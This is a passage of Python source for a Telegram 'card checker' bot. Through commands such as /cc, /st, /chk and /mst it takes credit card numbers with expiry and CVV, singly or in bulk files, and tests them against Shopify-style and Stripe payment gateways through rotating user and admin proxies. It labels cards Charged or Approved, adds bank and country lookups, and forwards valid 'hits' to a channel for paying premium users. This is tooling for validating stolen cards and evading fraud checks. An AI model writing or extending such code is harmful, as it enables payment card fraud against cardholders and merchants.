   ┣ ❌ Dᴇᴀᴅ (Iɢɴᴏʀᴇᴅ): {len(dead_proxies)}
   ┣ ⚠️ Exɪsᴛɪɴɢ (Sᴋɪᴘᴘᴇᴅ): {len(already_exists)}
   ┗ 📁 Tᴏᴛᴀʟ ɪɴ ᴘʀᴏxʏ.ᴛxᴛ: {len(load_proxies())}"""
            await status_msg.edit(premium_emoji(result_text), parse_mode='html')
        except Exception as e:
            await event.reply(premium_emoji(f"❌ Eʀʀᴏʀ: {e}"), parse_mode='html')

    else:
        # ✅ Normal user flow: supports up to 20 proxies at once
        parts = text.split(None, 1)
        if len(parts) < 2 or not parts[1].strip():
            await event.reply(premium_emoji(
                "❌ Usᴀɢᴇ:\n"
                "<code>/addproxy ip:port:username:password</code>\n"
                "Oʀ ᴡɪᴛʜᴏᴜᴛ ᴀᴜᴛʜ:\n"
                "<code>/addproxy ip:port</code>\n\n"
                "📋 Mᴜʟᴛɪᴘʟᴇ ᴘʀᴏxɪᴇs (ᴍᴀx 20):\n"
                "<code>/addproxy ip:port:user:pass\n"
                "ip:port:user:pass\n"
                "ip:port</code>"
            ), parse_mode='html')
            return

        # Extract all proxy lines (skip first line which is the command)
        raw_lines = parts[1].strip().split('\n')
        proxy_list = [line.strip() for line in raw_lines if line.strip()]

        # ✅ Limit to 20 proxies max
        MAX_PROXIES = 20
        if len(proxy_list) > MAX_PROXIES:
            await event.reply(premium_emoji(
                f"⚠️ Mᴀxɪᴍᴜᴍ {MAX_PROXIES} ᴘʀᴏxɪᴇs ᴀʟʟᴏᴡᴇᴅ ᴀᴛ ᴏɴᴄᴇ!\n\n"
                f"Yᴏᴜ sᴇɴᴛ {len(proxy_list)} ᴘʀᴏxɪᴇs.\n"
                f"Pʟᴇᴀsᴇ sᴇɴᴅ ᴍᴀx {MAX_PROXIES} ᴀᴛ ᴀ ᴛɪᴍᴇ."
            ), parse_mode='html')
            return

        # ✅ Validate all proxy formats first
        invalid_proxies = []
        valid_proxies = []
        for proxy in proxy_list:
            proxy_parts = proxy.split(':')
            if len(proxy_parts) not in [2, 4]:
                invalid_proxies.append(proxy)
            else:
                valid_proxies.append(proxy)

        if invalid_proxies:
            invalid_text = "\n".join([f"<code>{p[:40]}</code>" for p in invalid_proxies[:5]])
            await event.reply(premium_emoji(
                f"❌ Iɴᴠᴀʟɪᴅ ᴘʀᴏxʏ ғᴏʀᴍᴀᴛ ᴅᴇᴛᴇᴄᴛᴇᴅ!\n\n"
                f"Iɴᴠᴀʟɪᴅ:\n{invalid_text}\n\n"
                f"Usᴇ: <code>ip:port:username:password</code>\n"
                f"Oʀ: <code>ip:port</code>"
            ), parse_mode='html')
            return

        if not valid_proxies:
            await event.reply(premium_emoji("❌ Nᴏ ᴠᴀʟɪᴅ ᴘʀᴏxɪᴇs ғᴏᴜɴᴅ!"), parse_mode='html')
            return

        # ✅ If only 1 proxy
        if len(valid_proxies) == 1:
            proxy = valid_proxies[0]
            status_msg = await event.reply(
                premium_emoji(f"🔄 Cʜᴇᴄᴋɪɴɢ ʏᴏᴜʀ ᴘʀᴏxʏ..."),
                parse_mode='html'
            )
            result = await test_proxy(proxy)
            if result['status'] == 'alive':
                await set_user_proxy(user_id, proxy, status="alive")
                await status_msg.edit(premium_emoji(
                    f"✅ Pʀᴏxʏ Aᴅᴅᴇᴅ Sᴜᴄᴄᴇssғᴜʟʟʏ!\n\n"
                    f"<code>{proxy}</code>\n\n"
                    f"Yᴏᴜ ᴄᴀɴ ɴᴏᴡ ᴜsᴇ /cc"
                ), parse_mode='html')
            else:
                await status_msg.edit(premium_emoji(
                    f"❌ Pʀᴏxʏ ɪs DEAD!\n\n"
                    f"<code>{proxy}</code>\n\n"
                    f"Pʟᴇᴀsᴇ ᴛʀʏ ᴀ ᴅɪғғᴇʀᴇɴᴛ ᴘʀᴏxʏ."
                ), parse_mode='html')
            return

        # ✅ Multiple proxies: check all in parallel
        status_msg = await event.reply(
            premium_emoji(
                f"🔄 Cʜᴇᴄᴋɪɴɢ {len(valid_proxies)} ᴘʀᴏxɪᴇs ɪɴ ᴘᴀʀᴀʟʟᴇʟ..."
            ),
            parse_mode='html'
        )

        # ✅ Run all proxy checks at the same time (parallel)
        tasks = [test_proxy(proxy) for proxy in valid_proxies]
        results = await asyncio.gather(*tasks)

        alive_proxies = []
        dead_proxies = []

        for res in results:
            if res['status'] == 'alive':
                alive_proxies.append(res['proxy'])
            else:
                dead_proxies.append(res['proxy'])

        if alive_proxies:
            # ✅ Save the FIRST alive proxy as user's personal proxy
            best_proxy = alive_proxies[0]
            await set_user_proxy(user_id, best_proxy, status="alive")

            alive_text = "\n".join([f"✅ <code>{p}</code>" for p in alive_proxies])
            dead_text = "\n".join([f"❌ <code>{p}</code>" for p in dead_proxies]) if dead_proxies else "None"

            await status_msg.edit(premium_emoji(
                f"✅ Pʀᴏxʏ Cʜᴇᴄᴋ Cᴏᴍᴘʟᴇᴛᴇ!\n\n"
                f"📊 Rᴇsᴜʟᴛs:\n"
                f"   ┣ ✅ Aʟɪᴠᴇ: {len(alive_proxies)}\n"
                f"   ┗ ❌ Dᴇᴀᴅ: {len(dead_proxies)}\n\n"
                f"🔌 Yᴏᴜʀ Aᴄᴛɪᴠᴇ Pʀᴏxʏ:\n"
                f"<code>{best_proxy}</code>\n\n"
                f"Yᴏᴜ ᴄᴀɴ ɴᴏᴡ ᴜsᴇ /cc ✅"
            ), parse_mode='html')
        else:
            # ✅ All proxies dead
            dead_text = "\n".join([f"❌ <code>{p}</code>" for p in dead_proxies])
            await status_msg.edit(premium_emoji(
                f"❌ Aʟʟ {len(dead_proxies)} Pʀᴏxɪᴇs Aʀᴇ DEAD!\n\n"
                f"{dead_text}\n\n"
                f"Pʟᴇᴀsᴇ ᴛʀʏ ᴅɪғғᴇʀᴇɴᴛ ᴘʀᴏxɪᴇs."
            ), parse_mode='html')

            
# ============ /cc COMMAND - MODIFIED ============
@bot.on(events.NewMessage(pattern=r'/cc\s+'))
async def single_cc_check(event):
    user_id = event.sender_id
    try:
        sender = await event.get_sender()
        username = sender.username if sender.username else f"user_{user_id}"
    except:
        username = f"user_{user_id}"

    # Step 1: Force Join Check
    joined = await check_force_join(user_id)
    if not joined:
        await send_force_join_message(event)
        return

    if not is_premium(user_id):
        await event.reply(premium_emoji("❌ Aᴄᴄᴇss Dᴇɴɪᴇᴅ\n\nOɴʟʏ ᴘʀᴇᴍɪᴜᴍ ᴜsᴇʀs ᴄᴀɴ ᴜsᴇ ᴛʜɪs ʙᴏᴛ."), parse_mode='html')
        return

    # Step 2: Proxy Requirement Check (ONLY for /cc, NOT for admins)
    if user_id not in ADMIN_ID and is_proxy_req_enabled():
        user_proxy_data = get_user_proxy(user_id)
        if user_proxy_data is None:
            # No proxy saved
            await event.reply(
                "⚠️ 𝙋𝙧𝙤𝙭𝙮 𝙍𝙚𝙦𝙪𝙞𝙧𝙚𝙙!\n"
                "𝙋𝙡𝙚𝙖𝙨𝙚 𝙖𝙙𝙙 𝙖 𝙥𝙧𝙤𝙭𝙮 𝙛𝙞𝙧𝙨𝙩 𝙪𝙨𝙞𝙣𝙜:\n"
                "/addproxy ip:port:username:password\n"
                "𝙊𝙧 𝙬𝙞𝙩𝙝𝙤𝙪𝙩 𝙖𝙪𝙩𝙝:\n"
                "/addproxy ip:port"
            )
            return
        if user_proxy_data.get('status') == 'dead':
            # Proxy is dead
            await event.reply(
                "⚠️ Your Proxy Dead\n"
                "𝙋𝙡𝙚𝙖𝙨𝙚 𝙖𝙙𝙙 𝙖 𝙥𝙧𝙤𝙭𝙮 𝙛𝙞𝙧𝙨𝙩 𝙪𝙨𝙞𝙣𝙜:\n"
                "/addproxy ip:port:username:password\n"
                "𝙊𝙧 𝙬𝙞𝙩𝙝𝙤𝙪𝙩 𝙖𝙪𝙩𝙝:\n"
                "/addproxy ip:port"
            )
            return

    sites = load_sites()
    proxies = load_proxies()
    if not sites:
        await event.reply(premium_emoji("❌ Nᴏ sɪᴛᴇs ᴀᴠᴀɪʟᴀʙʟᴇ. Pʟᴇᴀsᴇ ᴄᴏɴᴛᴀᴄᴛ ᴀᴅᴍɪɴ."), parse_mode='html')
        return
    if not proxies:
        await event.reply(premium_emoji("❌ Nᴏ ᴘʀᴏxɪᴇs ᴀᴠᴀɪʟᴀʙʟᴇ!\n\n⚠️ Pʟᴇᴀsᴇ ᴄᴏɴᴛᴀᴄᴛ ᴀᴅᴍɪɴ ᴛᴏ ᴀᴅᴅ ᴘʀᴏxɪᴇs."), parse_mode='html')
        return

    cc_input = event.message.text.split(' ', 1)[1].strip()
    cards = extract_cc(cc_input)
    if not cards:
        await event.reply(premium_emoji("❌ Iɴᴠᴀʟɪᴅ CC ғᴏʀᴍᴀᴛ. Usᴇ: <code>/cc ᴄᴀʀᴅ|ᴍᴍ|ʏʏ|ᴄᴠᴠ</code>"), parse_mode='html')
        return
    card = cards[0]
    status_msg = await event.reply(premium_emoji(f"🔄 Cʜᴇᴄᴋɪɴɢ <code>{card}</code>..."), parse_mode='html')
    try:
        result = await check_card_with_retry(card, sites, proxies, max_retries=20)
        brand, bin_type, level, bank, country, flag = await get_bin_info(card.split('|')[0])
        if result['status'] == 'Charged':
            status_header = "💎 CHARGED"
        elif result['status'] == 'Approved':
            status_header = "✅ APPROVED"
        else:
            status_header = "❌ DECLINED"
        final_resp = f"""{status_header}

💳 CC <code>{result['card']}</code>

🛒 Gᴀᴛᴇᴡᴀʏ {result.get('gateway', 'Unknown')}
📝 Rᴇsᴘᴏɴsᴇ {result['message'][:150]}
💸 Pʀɪᴄᴇ {result.get('price', '-')}

🆔 BIN Iɴғᴏ {brand} - {bin_type} - {level}
🏦 Bᴀɴᴋ {bank}
🥰 Cᴏᴜɴᴛʀʏ {country} {flag}

💡 Mᴀᴅᴇ ʙʏ @kesav82"""
        # Send to hits channel if approved/charged
        if result['status'] in ('Charged', 'Approved'):
            await send_hit_to_channel(
                result['card'], result['status'], result['message'],
                result.get('gateway', 'Unknown'), result.get('price', '-')
            )
        await status_msg.edit(premium_emoji(final_resp), parse_mode='html')
    except Exception as e:
        await status_msg.edit(premium_emoji(f"❌ Eʀʀᴏʀ: {e}"), parse_mode='html')

# ============ /st COMMAND - MODIFIED (Force Join added) ============
@bot.on(events.NewMessage(pattern=r'/st\s+'))
async def single_st_check(event):
    user_id = event.sender_id
    try:
        sender = await event.get_sender()
        username = sender.username if sender.username else f"user_{user_id}"
    except:
        username = f"user_{user_id}"

    # Step 1: Force Join Check
    joined = await check_force_join(user_id)
    if not joined:
        await send_force_join_message(event)
        return

    if not is_premium(user_id):
        await event.reply(premium_emoji("❌ Aᴄᴄᴇss Dᴇɴɪᴇᴅ\n\nOɴʟʏ ᴘʀᴇᴍɪᴜᴍ ᴜsᴇʀs ᴄᴀɴ ᴜsᴇ ᴛʜɪs ʙᴏᴛ."), parse_mode='html')
        return

    # NO proxy requirement for /st
    proxies = load_proxies()
    if not proxies:
        await event.reply(premium_emoji("❌ Nᴏ ᴘʀᴏxɪᴇs ᴀᴠᴀɪʟᴀʙʟᴇ!\n\n⚠️ Pʟᴇᴀsᴇ ᴄᴏɴᴛᴀᴄᴛ ᴀᴅᴍɪɴ ᴛᴏ ᴀᴅᴅ ᴘʀᴏxɪᴇs."), parse_mode='html')
        return
    cc_input = event.message.text.split(' ', 1)[1].strip()
    cards = extract_cc(cc_input)
    if not cards:
        await event.reply(premium_emoji("❌ Iɴᴠᴀʟɪᴅ CC ғᴏʀᴍᴀᴛ. Usᴇ: <code>/st ᴄᴀʀᴅ|ᴍᴍ|ʏʏ|ᴄᴠᴠ</code>"), parse_mode='html')
        return
    card = cards[0]
    status_msg = await event.reply(premium_emoji(f"🔄 Cʜᴇᴄᴋɪɴɢ <code>{card}</code>..."), parse_mode='html')
    try:
        result = await check_stripe_auth_with_retry(card, proxies, max_retries=20)
        brand, bin_type, level, bank, country, flag = await get_bin_info(card.split('|')[0])
        if result['status'] == 'Charged':
            status_header = "💎 CHARGED"
        elif result['status'] == 'Approved':
            status_header = "✅ APPROVED"
        else:
            status_header = "❌ DECLINED"
        final_resp = f"""{status_header}

💳 CC <code>{result['card']}</code>

🛒 Gᴀᴛᴇᴡᴀʏ {result.get('gateway', 'Stripe Auth')}
📝 Rᴇsᴘᴏɴsᴇ {result['message'][:150]}

🆔 BIN Iɴғᴏ {brand} - {bin_type} - {level}
🏦 Bᴀɴᴋ {bank}
🥰 Cᴏᴜɴᴛʀʏ {country} {flag}

💡 Mᴀᴅᴇ ʙʏ @kesav82"""
        # Send to hits channel if approved/charged
        if result['status'] in ('Charged', 'Approved'):
            await send_hit_to_channel(
                result['card'], result['status'], result['message'],
                result.get('gateway', 'Stripe Auth'), result.get('price', '-')
            )
        await status_msg.edit(premium_emoji(final_resp), parse_mode='html')
    except Exception as e:
        await status_msg.edit(premium_emoji(f"❌ Eʀʀᴏʀ: {e}"), parse_mode='html')

# ============ /chk COMMAND (UNCHANGED) ============
@bot.on(events.NewMessage(pattern='/chk'))
async def check_command(event):
    user_id = event.sender_id
    try:
        sender = await event.get_sender()
        username = sender.username if sender.username else f"user_{user_id}"
    except:
        username = f"user_{user_id}"
    if user_id not in PLATINUM:
        await event.reply(premium_emoji("❌ Only Platinum users can use this command."), parse_mode='html')
        return
    await process_file_with_filters(event, user_id)

# ============ /mst COMMAND (UNCHANGED) ============
@bot.on(events.NewMessage(pattern='/mst'))
async def mass_st_check(event):
    user_id = event.sender_id
    try:
        sender = await event.get_sender()
        username = sender.username if sender.username else f"user_{user_id}"
    except:
        username = f"user_{user_id}"
    if user_id not in PLATINUM:
        await event.reply(premium_emoji("❌ Only Platinum users can use this command."), parse_mode='html')
        return
    await process_st_file_with_filters(event, user_id)

async def process_st_file_with_filters(event, user_id):
    if not event.reply_to_msg_id:
        await event.reply(premium_emoji("❌ Pʟᴇᴀsᴇ ʀᴇᴘʟʏ ᴛᴏ ᴀ .ᴛxᴛ ғɪʟᴇ."), parse_mode='html')
        return
    reply_msg = await event.get_reply_message()
    if not reply_msg.file or not reply_msg.file.name.endswith('.txt'):
        await event.reply(premium_emoji("❌ Pʟᴇᴀsᴇ ʀᴇᴘʟʏ ᴛᴏ ᴀ .ᴛxᴛ ғɪʟᴇ."), parse_mode='html')
        return
    file_path = await reply_msg.download_media()
    try:
        async with aiofiles.open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            content = await f.read()
        cards = extract_cc(content)
        if not cards:
            await event.reply(premium_emoji("❌ Nᴏ ᴠᴀʟɪᴅ ᴄᴀʀᴅs ғᴏᴜɴᴅ ɪɴ ғɪʟᴇ."), parse_mode='html')
            os.remove(file_path)
            return
        st_key = f"st_{user_id}"
        TEMP_FILE_DATA[st_key] = {'cards': cards, 'file_path': file_path}
        filters = await load_price_filters()
        gateway_filters = filters.get('shopify_global', DEFAULT_FILTERS)
        buttons = []
        row = []
        for i, f in enumerate(gateway_filters):
            row.append(Button.inline(
                f["name"],
                f"st_price_fltr:{i}:{user_id}".encode(),
                style="primary", icon=5348503265967355284
            ))
            if len(row) == 2:
                buttons.append(row)
                row = []
        if row:
            buttons.append(row)
        buttons.append([Button.inline(
            "  Cᴀɴᴄᴇʟ", b"st_cancel_filter",
            style="danger", icon=5447647474984449520
        )])
        await event.reply(
            premium_emoji(f"📁 Fɪʟᴇ ʟᴏᴀᴅᴇᴅ: {len(cards)} ᴄᴀʀᴅs ғᴏᴜɴᴅ!\n\n💰 Sᴇʟᴇᴄᴛ ᴀ ᴘʀɪᴄᴇ ғɪʟᴛᴇʀ:"),
            buttons=buttons, parse_mode='html'
        )
    except Exception as e:
        await event.reply(premium_emoji(f"❌ Eʀʀᴏʀ: {e}"), parse_mode='html')
        if os.path.exists(file_path):
            os.remove(file_path)

@bot.on(events.CallbackQuery(pattern=rb"st_price_fltr:(\d+):(\d+)"))
async def st_price_filter_callback(event):
    match = event.pattern_match
    filter_index = int(match.group(1).decode())
    user_id = int(match.group(2).decode())
    if event.sender_id != user_id:
        await event.answer("❌ Nᴏᴛ ʏᴏᴜʀ ғɪʟᴇ!", alert=True)
        return
    st_key = f"st_{user_id}"
    if st_key not in TEMP_FILE_DATA:
        await event.edit(premium_emoji("❌ Fɪʟᴇ ɴᴏᴛ ғᴏᴜɴᴅ! Pʟᴇᴀsᴇ ᴜᴘʟᴏᴀᴅ ᴀɢᴀɪɴ."), parse_mode='html')
        return
    filters = await load_price_filters()
    gateway_filters = filters.get('shopify_global', DEFAULT_FILTERS)
    if filter_index >= len(gateway_filters):
        await event.answer("❌ Iɴᴠᴀʟɪᴅ ғɪʟᴛᴇʀ!", alert=True)
        return
    file_data = TEMP_FILE_DATA.pop(st_key)
    cards = file_data['cards']
    file_path = file_data['file_path']
    if os.path.exists(file_path):
        try:
            os.remove(file_path)
        except:
            pass
    proxies = load_proxies()
    if not proxies:
        await event.edit(
            premium_emoji("❌ Nᴏ ᴘʀᴏxɪᴇs ᴀᴠᴀɪʟᴀʙʟᴇ!\n\n⚠️ Pʟᴇᴀsᴇ ᴄᴏɴᴛᴀᴄᴛ ᴀᴅᴍɪɴ ᴛᴏ ᴀᴅᴅ ᴘʀᴏxɪᴇs."),
            parse_mode='html'
        )
        return
    await event.edit(
        premium_emoji(f"🚀 Sᴛᴀʀᴛɪɴɢ Sᴛʀɪᴘᴇ Aᴜᴛʜ ᴄʜᴇᴄᴋ!\n\n💳 Cᴀʀᴅs: {len(cards)}"),
        parse_mode='html'
    )
    await start_st_mass_check(user_id, cards, event)
    await event.answer(f"✅ Sᴛᴀʀᴛᴇᴅ Sᴛʀɪᴘᴇ Aᴜᴛʜ ᴄʜᴇᴄᴋ ᴡɪᴛʜ {len(cards)} ᴄᴀʀᴅs!", alert=False)

@bot.on(events.CallbackQuery(data=b"st_cancel_filter"))
async def st_cancel_filter_callback(event):
    user_id = event.sender_id
    st_key = f"st_{user_id}"
    if st_key in TEMP_FILE_DATA:
        file_data = TEMP_FILE_DATA.pop(st_key)
        if os.path.exists(file_data['file_path']):
            try:
                os.remove(file_data['file_path'])
            except:
                pass
    await event.edit(premium_emoji("❌ Cᴀɴᴄᴇʟʟᴇᴅ."), parse_mode='html')
    await event.answer("✅ Cᴀɴᴄᴇʟʟᴇᴅ", alert=True)

# ============ PROXY MANAGEMENT (Admin) ============
@bot.on(events.NewMessage(pattern='/proxy'))
async def proxy_command(event):
    user_id = event.sender_id
    if user_id not in ADMIN_ID:
        return
    proxies = load_proxies()
    if not proxies:
        await event.reply(premium_emoji("❌ Pʀᴏxʏ Nᴏᴛ Fᴏᴜɴᴅ!"), parse_mode='html')
        return
    status_msg = await event.reply(premium_emoji(f"🔄 Cʜᴇᴄᴋɪɴɢ {len(proxies)} ᴘʀᴏxɪᴇs..."), parse_mode='html')
    alive_proxies = []
    dead_proxies = []
    batch_size = 1
    try:
        for i in range(0, len(proxies), batch_size):
            batch = proxies[i:i + batch_size]
            tasks = [test_proxy(proxy) for proxy in batch]
            results = await asyncio.gather(*tasks)
            for res in results:
                if res['status'] == 'alive':
                    alive_proxies.append(res['proxy'])
                else:
                    dead_proxies.append(res['proxy'])
            await status_msg.edit(premium_emoji(
                f"🔄 Cʜᴇᴄᴋɪɴɢ ᴘʀᴏxɪᴇs...\n\n"
                f"Cʜᴇᴄᴋᴇᴅ: {len(alive_proxies) + len(dead_proxies)}/{len(proxies)}\n"
                f"Aʟɪᴠᴇ: {len(alive_proxies)}\n"
                f"Dᴇᴀᴅ: {len(dead_proxies)}"
            ), parse_mode='html')

        # Update global proxy.txt - keep only alive
        async with aiofiles.open(PROXY_FILE, 'w') as f:
            for proxy in alive_proxies:
                await f.write(f"{proxy}\n")

        # Mark dead user proxies in user_proxies.json
        user_proxies_data = load_user_proxies()
        for uid, pdata in user_proxies_data.items():
            if isinstance(pdata, dict):
                user_proxy_str = pdata.get('proxy', '')
            else:
                user_proxy_str = str(pdata)
            if user_proxy_str in dead_proxies:
                user_proxies_data[uid]['status'] = 'dead'
        await save_user_proxies(user_proxies_data)

        await status_msg.edit(premium_emoji(
            f"✅ Pʀᴏxʏ Cʜᴇᴄᴋ Cᴏᴍᴘʟᴇᴛᴇ!\n\n"
            f"Tᴏᴛᴀʟ: {len(proxies)}\n"
            f"Aʟɪᴠᴇ: {len(alive_proxies)}\n"
            f"Rᴇᴍᴏᴠᴇᴅ: {len(dead_proxies)}\n"
            f"⚠️ Usᴇʀ ᴅᴇᴀᴅ ᴘʀᴏxɪᴇs ᴍᴀʀᴋᴇᴅ!"
        ), parse_mode='html')
    except Exception as e:
        await status_msg.edit(premium_emoji(f"❌ Eʀʀᴏʀ: {e}"), parse_mode='html')

@bot.on(events.NewMessage(pattern='/txtproxy'))
async def proxytxt_command(event):
    user_id = event.sender_id
    if user_id not in ADMIN_ID:
        return
    if not event.reply_to_msg_id:
        return await event.reply(premium_emoji("❌ Pʟᴇᴀsᴇ Rᴇᴘʟʏ Tᴏ A .TXT Pʀᴏxʏ Fɪʟᴇ!"), parse_mode="html")
    reply = await event.get_reply_message()
    if not reply.file or not reply.file.name.lower().endswith(".txt"):
        return await event.reply(premium_emoji("❌ Pʟᴇᴀsᴇ Rᴇᴘʟʏ Tᴏ A Vᴀʟɪᴅ .TXT Fɪʟᴇ!"), parse_mode="html")
    file_path = await reply.download_media()
    try:
        with open(file_path, "r", encoding="utf-8") as f:
            proxies = [line.strip() for line in f if line.strip()]
        if not proxies:
            return await event.reply(premium_emoji("❌ Nᴏ Pʀᴏxɪᴇs Fᴏᴜɴᴅ Iɴ Tʜᴇ Fɪʟᴇ!"), parse_mode="html")
        status_msg = await event.reply(premium_emoji(f"🔄 Cʜᴇᴄᴋɪɴɢ {len(proxies)} Pʀᴏxɪᴇs..."), parse_mode="html")
        current_proxies = load_proxies()
        alive_proxies = []
        dead_proxies = []
        already_exists = []
        proxies_to_check = []
        for proxy in proxies:
            if proxy in current_proxies:
                already_exists.append(proxy)
            else:
                proxies_to_check.append(proxy)
        batch_size = 10
        for i in range(0, len(proxies_to_check), batch_size):
            batch = proxies_to_check[i:i + batch_size]
            tasks = [test_proxy(proxy) for proxy in batch]
            results = await asyncio.gather(*tasks)
            for res in results:
                if res["status"] == "alive":
                    alive_proxies.append(res["proxy"])
                else:
                    dead_proxies.append(res["proxy"])
            await status_msg.edit(
                premium_emoji(
                    f"🔄 Cʜᴇᴄᴋɪɴɢ Pʀᴏxɪᴇs...\n\n"
                    f"Checked: {len(alive_proxies) + len(dead_proxies)}/{len(proxies_to_check)}\n"
                    f"Aʟɪᴠᴇ: {len(alive_proxies)}\n"
                    f"Dᴇᴀᴅ: {len(dead_proxies)}"
                ),
                parse_mode="html"
            )
        async with aiofiles.open(PROXY_FILE, "a") as f:
            for proxy in alive_proxies:
                await f.write(f"{proxy}\n")
        result_text = f"""✅ Pʀᴏxʏ Cʜᴇᴄᴋ & Aᴅᴅ Cᴏᴍᴘʟᴇᴛᴇ!

        📊 Rᴇsᴜʟᴛs:
            ┣ ✅ Aʟɪᴠᴇ (Aᴅᴅᴇᴅ): {len(alive_proxies)}
            ┣ ❌ Dᴇᴀᴅ (Iɢɴᴏʀᴇᴅ): {len(dead_proxies)}
            ┣ ⚠️ Exɪsᴛɪɴɢ (Sᴋɪᴘᴘᴇᴅ): {len(already_exists)}
            ┗ 📁 Tᴏᴛᴀʟ ɪɴ ᴘʀᴏxʏ.ᴛxᴛ: {len(load_proxies())}"""
        await status_msg.edit(premium_emoji(result_text), parse_mode="html")
    except Exception as e:
        await event.reply(premium_emoji(f"❌ Eʀʀᴏʀ: {e}"), parse_mode="html")

@bot.on(events.NewMessage(pattern=r'/chkproxy\s+'))
async def check_single_proxy(event):
    user_id = event.sender_id
    if user_id not in ADMIN_ID:
        return
    proxy = event.message.text.split(' ', 1)[1].strip()
    if not proxy:
        await event.reply(premium_emoji("❌ Usᴀɢᴇ: <code>/chkproxy ɪᴘ:ᴘᴏʀᴛ:ᴜsᴇʀ:ᴘᴀss</code>"), parse_mode='html')
        return
    status_msg = await event.reply(premium_emoji(f"🔄 Cʜᴇᴄᴋɪɴɢ ᴘʀᴏxʏ: <code>{proxy}</code>..."), parse_mode='html')
    try:
        result = await test_proxy(proxy)
        if result['status'] == 'alive':
            await status_msg.edit(premium_emoji(f"✅ Pʀᴏxʏ ɪs ALIVE!\n\n<code>{proxy}</code>"), parse_mode='html')
        else:
            await status_msg.edit(premium_emoji(f"❌ Pʀᴏxʏ ɪs DEAD!\n\n<code>{proxy}</code>"), parse_mode='html')
    except Exception as e:
        await status_msg.edit(premium_emoji(f"❌ Eʀʀᴏʀ: {e}"), parse_mode='html')

@bot.on(events.NewMessage(pattern=r'/rmproxy\s+'))
async def remove_single_proxy(event):
    user_id = event.sender_id
    if user_id not in ADMIN_ID:
        return
    proxy_to_remove = event.message.text.split(' ', 1)[1].strip()
    if not proxy_to_remove:
        await event.reply(premium_emoji("❌ Usᴀɢᴇ: <code>/rmproxy ɪᴘ:ᴘᴏʀᴛ:ᴜsᴇʀ:ᴘᴀss</code>"), parse_mode='html')
        return
    current_proxies = load_proxies()
    if proxy_to_remove not in current_proxies:
        await event.reply(premium_emoji(f"❌ Pʀᴏxʏ ɴᴏᴛ ғᴏᴜɴᴅ: <code>{proxy_to_remove}</code>"), parse_mode='html')
        return
    new_proxies = [p for p in current_proxies if p != proxy_to_remove]
    async with aiofiles.open(PROXY_FILE, 'w') as f:
        for proxy in new_proxies:
            await f.write(f"{proxy}\n")
    await event.reply(premium_emoji(f"✅ Pʀᴏxʏ ʀᴇᴍᴏᴠᴇᴅ!\n\n<code>{proxy_to_remove}</code>"), parse_mode='html')

@bot.on(events.NewMessage(pattern=r'/rmproxyindex\s+'))
async def remove_proxy_by_index(event):
    user_id = event.sender_id
    if user_id not in ADMIN_ID:
        return
    indices_str = event.message.text.split(' ', 1)[1].strip()
    if not indices_str:
        await event.reply(premium_emoji("❌ Usᴀɢᴇ: <code>/rmproxyindex 1,2,3</code>"), parse_mode='html')
        return
    try:
        indices = [int(i.strip()) - 1 for i in indices_str.split(',')]
    except ValueError:
        await event.reply(premium_emoji("❌ Iɴᴠᴀʟɪᴅ ɪɴᴅɪᴄᴇs. Usᴇ ɴᴜᴍʙᴇʀs sᴇᴘᴀʀᴀᴛᴇᴅ ʙʏ ᴄᴏᴍᴍᴀs."), parse_mode='html')
        return
    current_proxies = load_proxies()
    if not current_proxies:
        await event.reply(premium_emoji("❌ Nᴏ ᴘʀᴏxɪᴇs ɪɴ ᴘʀᴏxʏ.ᴛxᴛ"), parse_mode='html')
        return
    removed = []
    new_proxies = []
    for i, proxy in enumerate(current_proxies):
        if i in indices:
            removed.append(proxy)
        else:
            new_proxies.append(proxy)
    if not removed:
        await event.reply(premium_emoji("❌ Nᴏ ᴠᴀʟɪᴅ ɪɴᴅɪᴄᴇs ғᴏᴜɴᴅ."), parse_mode='html')
        return
    async with aiofiles.open(PROXY_FILE, 'w') as f:
        for proxy in new_proxies:
            await f.write(f"{proxy}\n")
    removed_text = "\n".join(removed[:10])
    await event.reply(premium_emoji(f"✅ Rᴇᴍᴏᴠᴇᴅ {len(removed)} ᴘʀᴏxɪᴇs!\n\nRᴇᴍᴏᴠᴇᴅ:\n<code>{removed_text}</code>"), parse_mode='html')

@bot.on(events.NewMessage(pattern='/clearproxy'))
async def clear_all_proxies(event):
    user_id = event.sender_id
    if user_id not in ADMIN_ID:
        return
    current_proxies = load_proxies()
    count = len(current_proxies)
    if count == 0:
        await event.reply(premium_emoji("❌ ᴘʀᴏxʏ.ᴛxᴛ ɪs ᴀʟʀᴇᴀᴅʏ ᴇᴍᴘᴛʏ."), parse_mode='html')
        return
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    backup_filename = f"proxy_backup_{user_id}_{timestamp}.txt"
    try:
        async with aiofiles.open(backup_filename, 'w') as f:
            for proxy in current_proxies:
                await f.write(f"{proxy}\n")
        await event.reply(premium_emoji(f"📦 Bᴀᴄᴋᴜᴘ ᴄʀᴇᴀᴛᴇᴅ!\n\nSᴇɴᴅɪɴɢ ʙᴀᴄᴋᴜᴘ ᴏғ {count} ᴘʀᴏxɪᴇs..."), file=backup_filename, parse_mode='html')
        try:
            os.remove(backup_filename)
        except:
            pass
    except Exception as e:
        await event.reply(premium_emoji(f"❌ Eʀʀᴏʀ ᴄʀᴇᴀᴛɪɴɢ ʙᴀᴄᴋᴜᴘ: {e}"), parse_mode='html')
        return
    async with aiofiles.open(PROXY_FILE, 'w') as f:
        await f.write("")
    await event.reply(premium_emoji(f"✅ Cʟᴇᴀʀᴇᴅ ᴀʟʟ {count} ᴘʀᴏxɪᴇs!\n\nᴘʀᴏxʏ.ᴛxᴛ ɪs ɴᴏᴡ ᴇᴍᴘᴛʏ."), parse_mode='html')

# ============ MODIFIED: /getproxy - Plain lines only ============
@bot.on(events.NewMessage(pattern='/getproxy'))
async def get_all_proxies(event):
    user_id = event.sender_id
    if user_id not in ADMIN_ID:
        return
    current_proxies = load_proxies()
    if not current_proxies:
        await event.reply(premium_emoji("❌ Nᴏ ᴘʀᴏxɪᴇs ɪɴ ᴘʀᴏxʏ.ᴛxᴛ"), parse_mode='html')
        return
    if len(current_proxies) <= 50:
        proxy_list = "\n".join([f"<code>{p}</code>" for p in current_proxies])
        await event.reply(premium_emoji(f"📋 Aʟʟ Pʀᴏxɪᴇs ({len(current_proxies)}):\n\n{proxy_list}"), parse_mode='html')
    else:
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        filename = f"proxies_{user_id}_{timestamp}.txt"
        async with aiofiles.open(filename, 'w') as f:
            for proxy in current_proxies:
                # Plain lines - no numbering
                await f.write(f"{proxy}\n")
